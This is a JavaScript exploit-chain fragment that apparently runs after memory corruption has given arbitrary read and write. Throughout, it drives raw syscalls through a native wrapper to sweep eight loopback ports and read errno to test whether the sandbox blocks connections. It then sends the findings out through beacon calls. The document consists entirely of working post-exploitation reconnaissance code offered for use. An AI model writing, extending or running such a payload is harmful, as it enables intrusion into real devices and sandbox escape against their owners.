function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

// Loopback recon, frame 3: sweep 8 ports, then one live connect and a
// __error() call INSIDE the pivot plan - its result slot carries the
// per-thread errno pointer home. The parent then reads errno with the
// chain's arbitrary read (read32/read_memory needs no native_call).
// errno 61 = genuine refusal (map is real); 1/47 = sandbox blocks connect.
function poc_run() {
  const FD = 5;
  const PORTS = [9295, 9296, 9297, 41800, 987, 9302, 8443, 3128];
  const N = PORTS.length;

  const sa = malloc(16 * N);
  const err = malloc(8 * N);
  const lens = malloc(8 * N);

  for (let i = 0; i < N; i++) {
    const p = sa + 16 * i;
    write16(p, 2);
    write16(p + 2, ((PORTS[i] >> 8) | (PORTS[i] << 8)) & 0xffff);
    write32(p + 4, 0x0100007f);
    write32(err + 8 * i, 0xdead);
    write32(lens + 8 * i, 4);
  }

  const plan = [];
  for (let i = 0; i < N; i++) {
    plan.push(poc_syscall(0x61, [2, 1, 0]));
    plan.push(poc_syscall(0x62, [FD, sa + 16 * i, 16]));
    plan.push(poc_syscall(0x76, [FD, 0xffff, 4, err + 8 * i, lens + 8 * i]));
    plan.push(poc_syscall(0x6, [FD]));
  }
  plan.push(poc_syscall(0x61, [2, 1, 0]));
  plan.push(poc_syscall(0x62, [FD, sa, 16]));
  plan.push(poc_call(native_context.targets.errno_fn, []));

  setTimeout(() => {
    try {
      const r = [];
      for (let i = 0; i < N; i++) {
        r.push(PORTS[i] + ':e0x' + read32(err + 8 * i).toString(16));
      }
      beacon('SOE', r.join('|'));
      flush_beacons();

      const idx = plan.length;
      const ptr = BigInt(stage_view.getUint32(RESULT_OFF + idx * 8 + 4, true)) * 4294967296n +
        BigInt(stage_view.getUint32(RESULT_OFF + idx * 8, true));
      const en = read32(Number(ptr));
      beacon('ERRNO', 'ptr=0x' + ptr.toString(16) + '|errno=' + en);
      flush_beacons();
    } catch (e) {
      beacon('ERR_ERR', String(e));
      flush_beacons();
    }
  }, 2000);

  return plan;
}
